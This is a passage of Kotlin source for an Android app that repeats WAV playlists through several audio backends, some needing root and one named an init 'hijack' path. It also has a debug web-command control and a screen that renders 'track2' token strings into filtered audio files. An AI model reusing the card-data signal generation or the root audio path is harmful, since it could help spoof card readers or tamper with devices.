package com.a2m.audiorepeater

import org.json.JSONObject

import android.Manifest
import android.app.Activity
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.media.AudioAttributes
import android.media.AudioFormat
import android.media.AudioTrack
import android.media.MediaPlayer
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.SystemClock
import android.provider.OpenableColumns
import android.util.Log
import androidx.activity.ComponentActivity
import androidx.activity.compose.rememberLauncherForActivityResult
import androidx.activity.compose.setContent
import androidx.activity.enableEdgeToEdge
import androidx.activity.result.contract.ActivityResultContracts
import androidx.core.content.ContextCompat
import androidx.compose.foundation.horizontalScroll
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.height
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.size
import androidx.compose.foundation.layout.width
import androidx.compose.foundation.lazy.LazyColumn
import androidx.compose.foundation.lazy.itemsIndexed
import androidx.compose.foundation.lazy.rememberLazyListState
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.text.KeyboardOptions
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.filled.Add
import androidx.compose.material.icons.filled.Delete
import androidx.compose.material.icons.filled.MusicNote
import androidx.compose.material.icons.filled.PlayArrow
import androidx.compose.material.icons.filled.Stop
import androidx.compose.material3.Button
import androidx.compose.material3.Card
import androidx.compose.material3.CardDefaults
import androidx.compose.material3.Checkbox
import androidx.compose.material3.FilledTonalButton
import androidx.compose.material3.Icon
import androidx.compose.material3.IconButton
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.OutlinedTextField
import androidx.compose.material3.SnackbarHostState
import androidx.compose.material3.Surface
import androidx.compose.material3.Text
import androidx.compose.material3.TriStateCheckbox
import androidx.compose.runtime.Composable
import androidx.compose.runtime.DisposableEffect
import androidx.compose.runtime.LaunchedEffect
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateListOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.rememberCoroutineScope
import androidx.compose.runtime.saveable.rememberSaveable
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.state.ToggleableState
import androidx.compose.ui.text.input.KeyboardType
import androidx.compose.ui.text.style.TextOverflow
import androidx.compose.ui.unit.dp
import com.a2m.audiorepeater.ui.theme.AudioRepeaterTheme
import java.io.EOFException
import java.io.BufferedReader
import java.io.File
import java.io.FileInputStream
import java.io.FileOutputStream
import java.io.OutputStream
import java.io.RandomAccessFile
import java.net.InetAddress
import java.net.ServerSocket
import java.net.Socket
import java.nio.charset.StandardCharsets
import java.util.Locale
import java.util.UUID
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicReference
import kotlin.math.roundToInt
import kotlin.math.roundToLong
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import kotlinx.coroutines.sync.Mutex
import kotlinx.coroutines.sync.withLock
import kotlinx.coroutines.withContext

class MainActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        if (BuildConfig.DEBUG) File(filesDir, "web-control-version").writeText("1")
        if (BuildConfig.DEBUG && intent.getBooleanExtra("debugExportPlayback", false)) {
            Thread {
                exportPlaybackCapabilities(applicationContext)
                runOnUiThread { finish() }
            }.start()
            return
        }
        val debugAudioConfig = if (BuildConfig.DEBUG) {
            DebugAudioConfig.from(intent) ?: applicationContext.loadPersistedDebugAudioConfig()
        } else null
        enableEdgeToEdge()
        setContent {
            AudioRepeaterTheme {
                AudioRepeaterApp(debugAudioConfig = debugAudioConfig)
            }
        }
    }
}

@Composable
internal fun AudioRepeaterApp(debugAudioConfig: DebugAudioConfig? = null) {
    val context = androidx.compose.ui.platform.LocalContext.current
    val snackbarHostState = remember { SnackbarHostState() }
    val scope = rememberCoroutineScope()
    val items = remember {
        context.clearAudioCache()
        mutableStateListOf<WavAudioItem>()
    }
    var screen by rememberSaveable { mutableStateOf(RepeaterScreen.PLAYBACK) }
    val playbackScroll = rememberLazyListState()
    var testToken by rememberSaveable { mutableStateOf("") }
    var testFilterLength by rememberSaveable { mutableStateOf(64) }
    var testFilters by remember { mutableStateOf<Map<Int, DoubleArray>>(emptyMap()) }
    var defaultRepeatText by rememberSaveable { mutableStateOf("1") }
    var sameFileDelayText by rememberSaveable { mutableStateOf("0") }
    var differentFileDelayText by rememberSaveable { mutableStateOf("0") }
    var playbackState by remember { mutableStateOf<PlaybackUiState>(PlaybackUiState.Idle) }
    var recordingState by remember { mutableStateOf<RecordingUiState>(RecordingUiState.Idle) }
    var webPlaybackError by remember { mutableStateOf<String?>(null) }
    var webKeepAwake by remember { mutableStateOf(false) }
    var isImporting by remember { mutableStateOf(false) }
    val initSupported = remember { deviceSupportsInitAlsa() }
    var rootAvailable by remember { mutableStateOf(false) }
    var rootCheckComplete by remember { mutableStateOf(false) }
    var rootCheckGeneration by remember { mutableStateOf(0) }
    var debugConfigLoaded by remember { mutableStateOf(false) }
    var selectedBackend by rememberSaveable { mutableStateOf(PlaybackBackend.AUDIO_TRACK) }
    var processing by rememberSaveable { mutableStateOf(PlaybackProcessing()) }
    val useAaudioExclusive = selectedBackend == PlaybackBackend.AAUDIO
    val useDirectAlsa = selectedBackend == PlaybackBackend.ALSA_ROOT
    val useDirectAlsaInitHijack = selectedBackend == PlaybackBackend.ALSA_INIT
    LaunchedEffect(rootCheckGeneration) {
        rootCheckComplete = false
        rootAvailable = withContext(Dispatchers.IO) { hasRootAccess() }
        selectedBackend = availableBackend(selectedBackend, rootAvailable, initSupported)
        rootCheckComplete = true
    }
    var recordUnprocessed by rememberSaveable {
        mutableStateOf(debugAudioConfig?.recordUnprocessed ?: false)
    }
    var pendingPlaybackRequest by remember { mutableStateOf<QueuePlaybackRequest?>(null) }
    var playbackPathStatus by remember {
        mutableStateOf(
            selectedPlaybackPathStatus(
                useDirectAlsa,
                useAaudioExclusive,
                useDirectAlsaInitHijack
            )
        )
    }
    val player = remember {
        AudioQueuePlayer(
            context = context.applicationContext,
            onStateChanged = { playbackState = it },
            onPathStatusChanged = { playbackPathStatus = it },
            onRecordingStateChanged = { state ->
                recordingState = state
                if (state is RecordingUiState.Failed) webPlaybackError = state.message
                if (state is RecordingUiState.Completed) {
                    scope.launch {
                        snackbarHostState.showSnackbar(
                            "UNPROCESSED recording saved: ${File(state.filePath).name}"
                        )
                    }
                }
            },
            onError = { message ->
                webPlaybackError = message
                scope.launch {
                    snackbarHostState.showSnackbar(message)
                }
            }
        )
    }
    val isPlaying = playbackState !is PlaybackUiState.Idle
    LaunchedEffect(isPlaying, webKeepAwake) {
        if (webKeepAwake) {
            kotlinx.coroutines.delay(500)
            if (!isPlaying && player.isPlaybackSettled()) {
                (context as? Activity)?.window?.clearFlags(android.view.WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON)
                webKeepAwake = false
            }
        }
    }
    LaunchedEffect(selectedBackend) {
        if (!isPlaying) playbackPathStatus = selectedPlaybackPathStatus(
            useDirectAlsa, useAaudioExclusive, useDirectAlsaInitHijack)
    }
    val defaultRepeat = defaultRepeatText.toPositiveRepeatCountOrNull()
    val sameFileDelayMillis = sameFileDelayText.toDelayMillisOrNull()
    val differentFileDelayMillis = differentFileDelayText.toDelayMillisOrNull()
    val canPlay = rootCheckComplete && debugConfigLoaded && !isPlaying &&
        !isImporting &&
        items.any { it.isPlaybackEnabled } &&
        sameFileDelayMillis != null &&
        differentFileDelayMillis != null &&
        items.filter { it.isPlaybackEnabled }
            .all { it.repeatText.toPositiveRepeatCountOrNull() != null }

    val documentLauncher = rememberLauncherForActivityResult(
        contract = ActivityResultContracts.StartActivityForResult()
    ) { result ->
        if (result.resultCode != Activity.RESULT_OK) return@rememberLauncherForActivityResult

        val uris = result.data?.selectedDocumentUris().orEmpty()
        if (uris.isEmpty()) return@rememberLauncherForActivityResult

        val knownUris = items.mapTo(mutableSetOf()) { it.uri }
        val newItemRepeatText = (defaultRepeat ?: 1).toString()
        isImporting = true
        scope.launch {
            try {
                val importResult = withContext(Dispatchers.IO) {
                    context.importWavItems(
                        uris = uris,
                        knownUris = knownUris,
                        repeatText = newItemRepeatText
                    )
                }
                items.addAll(importResult.items)

                val message = when {
                    importResult.items.isNotEmpty() && importResult.skippedCount > 0 -> {
                        "Added ${importResult.items.size}; skipped ${importResult.skippedCount}"
                    }
                    importResult.items.isNotEmpty() -> "Added ${importResult.items.size} files"
                    else -> "No WAV files were added"
                }
                snackbarHostState.showSnackbar(message)
            } finally {
                isImporting = false
            }
        }
    }

    val recordingPermissionLauncher = rememberLauncherForActivityResult(
        contract = ActivityResultContracts.RequestPermission()
    ) { granted ->
        val request = pendingPlaybackRequest
        pendingPlaybackRequest = null
        if (granted && request != null) {
            player.play(request)
        } else if (!granted) {
            scope.launch {
                snackbarHostState.showSnackbar("Microphone permission is required to record audio")
            }
        }
    }
    val startOrRequestPlayback: (QueuePlaybackRequest) -> Unit = { request ->
        val needsPermission = request.recordUnprocessed &&
            ContextCompat.checkSelfPermission(
                context,
                Manifest.permission.RECORD_AUDIO
            ) != PackageManager.PERMISSION_GRANTED
        if (needsPermission) {
            pendingPlaybackRequest = request
            recordingPermissionLauncher.launch(Manifest.permission.RECORD_AUDIO)
        } else {
            player.play(request)
        }
    }

    DebugWebControl(rootCheckComplete && debugConfigLoaded, enabled = debugAudioConfig?.autoPlayOnLoad != true, onCommand = { command ->
        when (command.getString("action")) {
            "stop" -> { pendingPlaybackRequest = null; player.stop() }
            "configure", "play" -> {
                check(!isPlaying && pendingPlaybackRequest == null && player.isPlaybackSettled()) { "Playback is already active." }
                val settings = command.getJSONObject("settings")
                val backend = PlaybackBackend.valueOf(settings.getString("backend"))
                check(availableBackend(backend, rootAvailable, initSupported) == backend) { "Requested playback path is unavailable." }
                val requestedProcessing = parseDebugProcessing(settings.getJSONObject("processing").toString())
                requestedProcessing.validateFor(backend)
                val same = command.getDouble("repeat_delay")
                val different = command.getDouble("file_delay")
                require(same.isFinite() && same in 0.0..3600.0 && different.isFinite() && different in 0.0..3600.0)
                val entries = command.getJSONArray("entries")
                require(entries.length() in 0..100)
                val knownPaths = context.loadPersistedDebugAudioConfig()?.localPaths.orEmpty().toSet()
                command.optJSONArray("expected_paths")?.let { expected ->
                    require((0 until expected.length()).map { expected.getString(it) } == items.map { it.localPath }) { "The app playlist changed; reload it before playback." }
                }
                val uploadRoot = File(context.filesDir, "viewer-inputs").canonicalPath + "/"
                val loaded = (0 until entries.length()).map { i ->
                    val entry = entries.getJSONObject(i)
                    val path = entry.getString("path")
                    val file = File(path)
                    require(file.isFile && (path in knownPaths || file.canonicalPath.startsWith(uploadRoot))) { "Reload the playlist before playback." }
                    val repeats = entry.getInt("repeats")
                    require(repeats in 1..100000)
                    WavAudioItem("debug://$path", path, File(path).name, repeats.toString(), entry.getBoolean("enabled"), false)
                }
                require(loaded.map { it.localPath }.distinct().size == loaded.size)
                val selected = loaded.filter { it.isPlaybackEnabled }
                val record = command.getBoolean("record")
                if (command.getString("action") == "play") {
                    require(selected.isNotEmpty()) { "Select at least one file." }
                    check(!record || ContextCompat.checkSelfPermission(context, Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED) { "Allow microphone access in AudioRepeater first." }
                }
                items.clear(); items.addAll(loaded)
                loaded.forEach { context.setPersistedPlaybackEnabled(it.localPath, it.isPlaybackEnabled) }
                selectedBackend = backend; processing = requestedProcessing; recordUnprocessed = record
                defaultRepeatText = command.getInt("default_repeats").toString()
                sameFileDelayText = same.toString(); differentFileDelayText = different.toString()
                context.savePersistedDebugAudioConfig(DebugAudioConfig(
                    loaded.map { it.localPath }, command.getInt("default_repeats"), same.toString(), different.toString(),
                    backend == PlaybackBackend.AAUDIO, backend == PlaybackBackend.ALSA_ROOT,
                    backend == PlaybackBackend.ALSA_INIT, false, false,
                    settings.optInt("pcm_profile", -1).takeIf { it >= 0 }, record, false, requestedProcessing))
                webPlaybackError = null
                if (command.getString("action") == "play") {
                    (context as? Activity)?.window?.addFlags(android.view.WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON)
                    webKeepAwake = true
                    startOrRequestPlayback(QueuePlaybackRequest(
                        selected.map { QueueItem(it.uri, it.localPath, it.displayName, it.repeatText.toInt()) },
                        (same * 1000).roundToLong(), (different * 1000).roundToLong(),
                        backend == PlaybackBackend.AAUDIO, backend == PlaybackBackend.ALSA_ROOT,
                        backend == PlaybackBackend.ALSA_INIT, false, false,
                        settings.optInt("pcm_profile", -1).takeIf { it >= 0 }, record, requestedProcessing))
                }
            }
            else -> error("Unknown web command")
        }
    }, status = {
        JSONObject().put("state", when (playbackState) {
            is PlaybackUiState.Playing -> "playing"
            is PlaybackUiState.Waiting -> "waiting"
            else -> "idle"
        }).put("settled", player.isPlaybackSettled()).put("playback_generation", player.playbackGeneration()).put("error", webPlaybackError ?: JSONObject.NULL)
            .put("backend", selectedBackend.name).put("processing", debugProcessingJson(processing))
            .put("record", recordUnprocessed).put("default_repeats", defaultRepeatText)
            .put("repeat_delay", sameFileDelayText).put("file_delay", differentFileDelayText)
            .put("path_status", playbackPathStatus)
            .put("recording", when (val state = recordingState) {
                is RecordingUiState.Recording -> JSONObject().put("state", "recording").put("file", File(state.filePath).name)
                is RecordingUiState.Completed -> JSONObject().put("state", "complete").put("file", File(state.filePath).name)
                else -> JSONObject().put("state", "idle")
            }).put("entries", org.json.JSONArray().apply { items.forEach {
                put(JSONObject().put("path", it.localPath).put("repeats", it.repeatText).put("enabled", it.isPlaybackEnabled))
            } }).apply {
                when (val state = playbackState) {
                    is PlaybackUiState.Playing -> { put("file", state.currentDisplayName); put("repeat", state.currentRepeat); put("repeats", state.totalRepeats) }
                    is PlaybackUiState.Waiting -> { put("file", state.currentDisplayName); put("repeat", state.nextRepeat); put("repeats", state.totalRepeats) }
                    else -> Unit
                }
            }
    })

    DisposableEffect(Unit) {
        onDispose {
            player.release()
            items.forEach { item -> deleteLocalFileIfOwned(item) }
        }
    }

    LaunchedEffect(debugAudioConfig, rootCheckComplete) {
        if (!rootCheckComplete || debugConfigLoaded) return@LaunchedEffect
        debugConfigLoaded = true
        var config = debugAudioConfig
        var debugFiles = config?.localPaths?.map { path -> File(path) }.orEmpty()
        if (config == null) {
            if (!BuildConfig.DEBUG) return@LaunchedEffect
            debugFiles = context.fallbackDebugAudioFiles()
            if (debugFiles.isEmpty()) return@LaunchedEffect
            config = DebugAudioConfig(
                localPaths = debugFiles.map { file -> file.absolutePath },
                repeatCount = 1,
                sameFileDelaySeconds = "0.8",
                differentFileDelaySeconds = "1.0",
                useAaudioExclusive = false,
                useDirectAlsa = false,
                useDirectAlsaInitHijack = false,
                useLowLatencyAudioTrack = false,
                forceStereoRouteAssist = false,
                directAlsaPcmDevice = null,
                recordUnprocessed = false,
                autoPlayOnLoad = false
            )
            Log.i(LOG_TAG, "debug fallback files=${debugFiles.size}")
        }
        if (debugFiles.any { file -> !file.exists() }) {
            val fallbackFiles = context.fallbackDebugAudioFiles()
            if (fallbackFiles.isNotEmpty()) {
                debugFiles = fallbackFiles
                val currentConfig = config
                config = DebugAudioConfig(
                    localPaths = debugFiles.map { file -> file.absolutePath },
                    repeatCount = currentConfig?.repeatCount ?: 1,
                    sameFileDelaySeconds = currentConfig?.sameFileDelaySeconds ?: "0.8",
                    differentFileDelaySeconds = currentConfig?.differentFileDelaySeconds ?: "1.0",
                    useAaudioExclusive = currentConfig?.useAaudioExclusive ?: false,
                    useDirectAlsa = currentConfig?.useDirectAlsa ?: false,
                    useDirectAlsaInitHijack = currentConfig?.useDirectAlsaInitHijack ?: false,
                    useLowLatencyAudioTrack = currentConfig?.useLowLatencyAudioTrack ?: false,
                    forceStereoRouteAssist = currentConfig?.forceStereoRouteAssist ?: false,
                    directAlsaPcmDevice = currentConfig?.directAlsaPcmDevice,
                    recordUnprocessed = currentConfig?.recordUnprocessed ?: false,
                    autoPlayOnLoad = currentConfig?.autoPlayOnLoad ?: true
                )
                Log.i(LOG_TAG, "debug path fallback files=${debugFiles.size}")
            }
        }
        val missingFile = debugFiles.firstOrNull { file -> !file.exists() }
        if (missingFile != null) {
            snackbarHostState.showSnackbar("Debug audio file not found: ${missingFile.name}")
            return@LaunchedEffect
        }

        val activeConfig = config ?: return@LaunchedEffect
        Log.i(LOG_TAG, "debug list files=${debugFiles.size}")

        val debugItems = debugFiles.map { file ->
            WavAudioItem(
                uri = "debug://${file.absolutePath}",
                localPath = file.absolutePath,
                displayName = file.name,
                repeatText = activeConfig.repeatCount.toString(),
                isPlaybackEnabled = context.isPersistedPlaybackEnabled(file.absolutePath),
                deleteLocalFileOnRemove = false
            )
        }
        items.clear()
        items.addAll(debugItems)
        defaultRepeatText = activeConfig.repeatCount.toString()
        sameFileDelayText = activeConfig.sameFileDelaySeconds
        differentFileDelayText = activeConfig.differentFileDelaySeconds
        val requestedBackend = PlaybackBackend.fromLegacy(activeConfig.useDirectAlsa,
            activeConfig.useDirectAlsaInitHijack, activeConfig.useAaudioExclusive)
        selectedBackend = availableBackend(requestedBackend, rootAvailable, initSupported)
        recordUnprocessed = activeConfig.recordUnprocessed
        processing = activeConfig.processing.forBackend(selectedBackend)
        playbackPathStatus = selectedPlaybackPathStatus(
            selectedBackend == PlaybackBackend.ALSA_ROOT,
            selectedBackend == PlaybackBackend.AAUDIO,
            selectedBackend == PlaybackBackend.ALSA_INIT
        )
        if (requestedBackend != selectedBackend && activeConfig.autoPlayOnLoad) {
            snackbarHostState.showSnackbar("Autoplay stopped: the requested ${requestedBackend.label} path is unavailable.")
            return@LaunchedEffect
        }
        if (activeConfig.autoPlayOnLoad) {
            context.savePersistedDebugAudioConfig(activeConfig)
            startOrRequestPlayback(
                QueuePlaybackRequest(
                    items = debugItems.filter { item -> item.isPlaybackEnabled }.map { item ->
                    QueueItem(
                        sourceUri = item.uri,
                        localPath = item.localPath,
                        displayName = item.displayName,
                        repeatCount = activeConfig.repeatCount
                    )
                    },
                    sameFileDelayMillis = activeConfig.sameFileDelaySeconds.toDelayMillisOrNull() ?: 0L,
                    differentFileDelayMillis = activeConfig.differentFileDelaySeconds.toDelayMillisOrNull() ?: 0L,
                    useAaudioExclusive = activeConfig.useAaudioExclusive,
                    useDirectAlsa = activeConfig.useDirectAlsa,
                    useDirectAlsaInitHijack = activeConfig.useDirectAlsaInitHijack,
                    useLowLatencyAudioTrack = activeConfig.useLowLatencyAudioTrack,
                    forceStereoRouteAssist = activeConfig.forceStereoRouteAssist,
                    directAlsaPcmDevice = activeConfig.directAlsaPcmDevice,
                    recordUnprocessed = activeConfig.recordUnprocessed,
                    processing = activeConfig.processing
                )
            )
        } else {
            Log.i(LOG_TAG, "restored persisted debug list files=${debugItems.size} without autoplay")
            Log.i(LOG_TAG, "restored persisted debug playback backend=${selectedBackend.name} processing=${debugProcessingJson(processing)}")
        }
    }

    RepeaterNavigation(screen, { screen = it }, snackbarHostState) { innerPadding ->
        if (screen == RepeaterScreen.TEST_TOKEN) {
            TestTokenScreen(
                padding = innerPadding,
                tokenText = testToken,
                onTokenChange = { testToken = it },
                filters = testFilters,
                onFiltersLoaded = { testFilters = it },
                selectedLength = testFilterLength,
                onLengthChange = { testFilterLength = it },
                canAdd = debugConfigLoaded && !isPlaying && !isImporting && pendingPlaybackRequest == null,
                onAdd = { track2, length, coefficients, maxNorm ->
                    if (!isImporting) {
                        isImporting = true
                        val id = UUID.randomUUID().toString()
                        val file = File(context.audioCacheDirectory(), "$id.wav")
                        val tokenLabel = track2.filter(Char::isDigit).takeLast(16).ifEmpty { "token" }
                        val normLabel = maxNorm.toString().replace('.', 'p')
                        val name = "${TestTokenSignal.CAMPAIGN}_G${length}_track2_${tokenLabel}_max${normLabel}.wav"
                        val repeats = (defaultRepeat ?: 1).toString()
                        scope.launch {
                            var added = false
                            val message = try {
                                val samples = withContext(Dispatchers.Default) {
                                    TestTokenSignal.render(track2, coefficients, maxNorm)
                                }
                                withContext(Dispatchers.IO) { file.writeTestTokenWav(samples) }
                                items.add(WavAudioItem("generated://$id", file.absolutePath, name, repeats, id = id))
                                added = true
                                screen = RepeaterScreen.PLAYBACK
                                "Added $name to playlist"
                            } catch (error: CancellationException) {
                                throw error
                            } catch (_: Exception) {
                                "Could not generate the test signal"
                            } finally {
                                if (!added) file.delete()
                                isImporting = false
                            }
                            snackbarHostState.showSnackbar(message)
                        }
                    }
                },
                showError = { message -> scope.launch { snackbarHostState.showSnackbar(message) } }
            )
            return@RepeaterNavigation
        }
        LazyColumn(
            state = playbackScroll,
            modifier = Modifier
                .fillMaxSize()
                .padding(innerPadding)
                .padding(horizontal = 12.dp, vertical = 8.dp),
            verticalArrangement = Arrangement.spacedBy(6.dp)
        ) {
            item(key = "playback-settings") {
                Column(verticalArrangement = Arrangement.spacedBy(6.dp)) {
                    PlaybackBackendControls(
                        selected = selectedBackend, rootAvailable = rootAvailable,
                        rootChecking = !rootCheckComplete, initSupported = initSupported, enabled = !isPlaying,
                        onSelect = { backend ->
                            selectedBackend = backend
                            playbackPathStatus = selectedPlaybackPathStatus(
                                backend == PlaybackBackend.ALSA_ROOT, backend == PlaybackBackend.AAUDIO,
                                backend == PlaybackBackend.ALSA_INIT)
                        },
                        onCheckRoot = { rootCheckGeneration += 1 }
                    )
                    Text(
                        text = playbackPathStatus,
                        style = MaterialTheme.typography.labelSmall,
                        color = MaterialTheme.colorScheme.onSurfaceVariant,
                        maxLines = 2,
                        overflow = TextOverflow.Ellipsis
                    )
                    PlaybackProcessingControls(
                        value = processing, onChange = { processing = it }, enabled = !isPlaying,
                        supportsProcessing = selectedBackend == PlaybackBackend.AUDIO_TRACK
                    )
                    SettingsDivider("Recording")
                    Row(Modifier.fillMaxWidth(), verticalAlignment = Alignment.CenterVertically) {
                        Checkbox(checked = recordUnprocessed, onCheckedChange = { recordUnprocessed = it },
                            enabled = !isPlaying, modifier = Modifier.size(36.dp))
                        Column(Modifier.weight(1f)) {
                            Text("Record microphone", style = MaterialTheme.typography.bodySmall)
                            RecordingStatusText(state = recordingState)
                        }
                    }
                    PhysicalAudioControls(processing.audioIo, { processing = processing.copy(audioIo=it) },
                        selectedBackend, rootAvailable, !isPlaying, recordUnprocessed)
                    Row(
                        modifier = Modifier.fillMaxWidth().horizontalScroll(rememberScrollState()),
                        horizontalArrangement = Arrangement.spacedBy(8.dp),
                        verticalAlignment = Alignment.CenterVertically
                    ) {
                        RepeatTextField(value = defaultRepeatText,
                            onValueChange = { defaultRepeatText = sanitizeRepeatInput(it) },
                            label = "Default repeats", modifier = Modifier.width(168.dp), enabled = !isPlaying)
                        FilledTonalButton(onClick = { documentLauncher.launch(createWavPickerIntent()) },
                            enabled = rootCheckComplete && debugConfigLoaded && !isPlaying && !isImporting && defaultRepeat != null) {
                            Icon(Icons.Default.Add, contentDescription = null, modifier = Modifier.size(16.dp))
                            Text(if (isImporting) "Adding" else "Add files")
                        }
                        FilledTonalButton(onClick = {
                            items.indices.forEach { index -> items[index] = items[index].copy(repeatText = defaultRepeatText) }
                        }, enabled = !isPlaying && defaultRepeat != null && items.isNotEmpty()) {
                            Text("Apply")
                        }
                        DelayTextField(value = sameFileDelayText,
                            onValueChange = { sameFileDelayText = sanitizeDelayInput(it) },
                            label = "Repeat delay (s)", modifier = Modifier.width(168.dp), enabled = !isPlaying)
                        DelayTextField(value = differentFileDelayText,
                            onValueChange = { differentFileDelayText = sanitizeDelayInput(it) },
                            label = "File delay (s)", modifier = Modifier.width(160.dp), enabled = !isPlaying)
                    }

                    Row(
                        modifier = Modifier.fillMaxWidth(),
                        horizontalArrangement = Arrangement.spacedBy(12.dp),
                        verticalAlignment = Alignment.CenterVertically
                    ) {
                        Button(
                            onClick = {
                                val queue = items.filter { item -> item.isPlaybackEnabled }.mapNotNull { item ->
                                    item.repeatText.toPositiveRepeatCountOrNull()?.let { repeatCount ->
                                        QueueItem(
                                            sourceUri = item.uri,
                                            localPath = item.localPath,
                                            displayName = item.displayName,
                                            repeatCount = repeatCount
                                        )
                                    }
                                }
                                startOrRequestPlayback(
                                    QueuePlaybackRequest(
                                        items = queue,
                                        sameFileDelayMillis = sameFileDelayMillis ?: 0L,
                                        differentFileDelayMillis = differentFileDelayMillis ?: 0L,
                                        useAaudioExclusive = useAaudioExclusive,
                                        useDirectAlsa = useDirectAlsa,
                                        useDirectAlsaInitHijack = useDirectAlsaInitHijack,
                                        useLowLatencyAudioTrack = false,
                                        forceStereoRouteAssist = false,
                                        directAlsaPcmDevice = null,
                                        recordUnprocessed = recordUnprocessed,
                                        processing = processing.forBackend(selectedBackend)
                                    )
                                )
                            },
                            enabled = canPlay
                        ) {
                            Icon(
                                imageVector = Icons.Default.PlayArrow,
                                contentDescription = null,
                                modifier = Modifier.size(18.dp)
                            )
                            Spacer(modifier = Modifier.width(8.dp))
                            Text(text = if (recordUnprocessed) "Play + record" else "Play")
                        }

                        FilledTonalButton(
                            onClick = { player.stop() },
                            enabled = isPlaying
                        ) {
                            Icon(
                                imageVector = Icons.Default.Stop,
                                contentDescription = null,
                                modifier = Modifier.size(18.dp)
                            )
                            Spacer(modifier = Modifier.width(8.dp))
                            Text(text = "Stop")
                        }

                        PlaybackStatusText(
                            state = playbackState,
                            modifier = Modifier.weight(1f)
                        )
                    }

                    Row(
                        modifier = Modifier.fillMaxWidth(),
                        verticalAlignment = Alignment.CenterVertically
                    ) {
                        Text(
                            text = "Queue (${items.count { it.isPlaybackEnabled }}/${items.size})",
                            modifier = Modifier.weight(1f),
                            style = MaterialTheme.typography.titleSmall
                        )
                        val selectionState = when {
                            items.isEmpty() || items.none { it.isPlaybackEnabled } -> ToggleableState.Off
                            items.all { it.isPlaybackEnabled } -> ToggleableState.On
                            else -> ToggleableState.Indeterminate
                        }
                        TriStateCheckbox(
                            state = selectionState,
                            onClick = {
                                val enableAll = selectionState != ToggleableState.On
                                items.indices.forEach { index ->
                                    val item = items[index]
                                    items[index] = item.copy(isPlaybackEnabled = enableAll)
                                    context.setPersistedPlaybackEnabled(item.localPath, enableAll)
                                }
                            },
                            enabled = !isPlaying && items.isNotEmpty(),
                            modifier = Modifier.size(36.dp)
                        )
                        Text(
                            text = "Select all",
                            style = MaterialTheme.typography.labelMedium
                        )
                    }
                }
            }

            if (items.isEmpty()) {
                item(key = "empty-queue") {
                    EmptyListSurface(modifier = Modifier.height(120.dp))
                }
            } else {
                itemsIndexed(
                    items = items,
                    key = { _, item -> item.id }
                ) { index, item ->
                    val currentUri = when (val state = playbackState) {
                        PlaybackUiState.Idle -> null
                        is PlaybackUiState.Playing -> state.currentUri
                        is PlaybackUiState.Waiting -> state.currentUri
                    }
                    val isCurrent = currentUri == item.uri
                    WavItemRow(
                        index = index,
                        item = item,
                        isCurrent = isCurrent,
                        enabled = !isPlaying,
                        onRepeatChange = { newValue ->
                            items[index] = item.copy(repeatText = sanitizeRepeatInput(newValue))
                        },
                        onPlaybackEnabledChange = { isPlaybackEnabled ->
                            items[index] = item.copy(isPlaybackEnabled = isPlaybackEnabled)
                            context.setPersistedPlaybackEnabled(
                                item.localPath,
                                isPlaybackEnabled
                            )
                        },
                        onDelete = {
                            val removedItem = items.removeAt(index)
                            deleteLocalFileIfOwned(removedItem)
                        }
                    )
                }
            }
        }
    }
}

@Composable
private fun RepeatTextField(
    value: String,
    onValueChange: (String) -> Unit,
    label: String,
    modifier: Modifier = Modifier,
    enabled: Boolean = true
) {
    OutlinedTextField(
        value = value,
        onValueChange = onValueChange,
        modifier = modifier.height(56.dp),
        enabled = enabled,
        label = { Text(text = label) },
        textStyle = MaterialTheme.typography.bodySmall,
        isError = value.toPositiveRepeatCountOrNull() == null,
        keyboardOptions = KeyboardOptions(keyboardType = KeyboardType.Number),
        singleLine = true
    )
}

@Composable
private fun DelayTextField(
    value: String,
    onValueChange: (String) -> Unit,
    label: String,
    modifier: Modifier = Modifier,
    enabled: Boolean = true
) {
    OutlinedTextField(
        value = value,
        onValueChange = onValueChange,
        modifier = modifier.height(56.dp),
        enabled = enabled,
        label = { Text(text = label) },
        textStyle = MaterialTheme.typography.bodySmall,
        isError = value.toDelayMillisOrNull() == null,
        keyboardOptions = KeyboardOptions(keyboardType = KeyboardType.Decimal),
        singleLine = true
    )
}

@Composable
private fun PlaybackStatusText(
    state: PlaybackUiState,
    modifier: Modifier = Modifier
) {
    val text = when (state) {
        PlaybackUiState.Idle -> "Idle"
        is PlaybackUiState.Playing -> {
            "${state.currentDisplayName} · ${state.currentRepeat}/${state.totalRepeats}"
        }
        is PlaybackUiState.Waiting -> {
            "${state.currentDisplayName} · waiting for ${state.nextRepeat}/${state.totalRepeats}"
        }
    }

    Text(
        text = text,
        modifier = modifier,
        maxLines = 2,
        overflow = TextOverflow.Ellipsis,
        style = MaterialTheme.typography.bodyMedium,
        color = MaterialTheme.colorScheme.onSurfaceVariant
    )
}

@Composable
private fun RecordingStatusText(state: RecordingUiState) {
    val text = when (state) {
        RecordingUiState.Idle -> "48 kHz · mono · PCM16 WAV"
        is RecordingUiState.Recording -> {
            val supportNote = if (state.platformReportsUnprocessedSupport == false) {
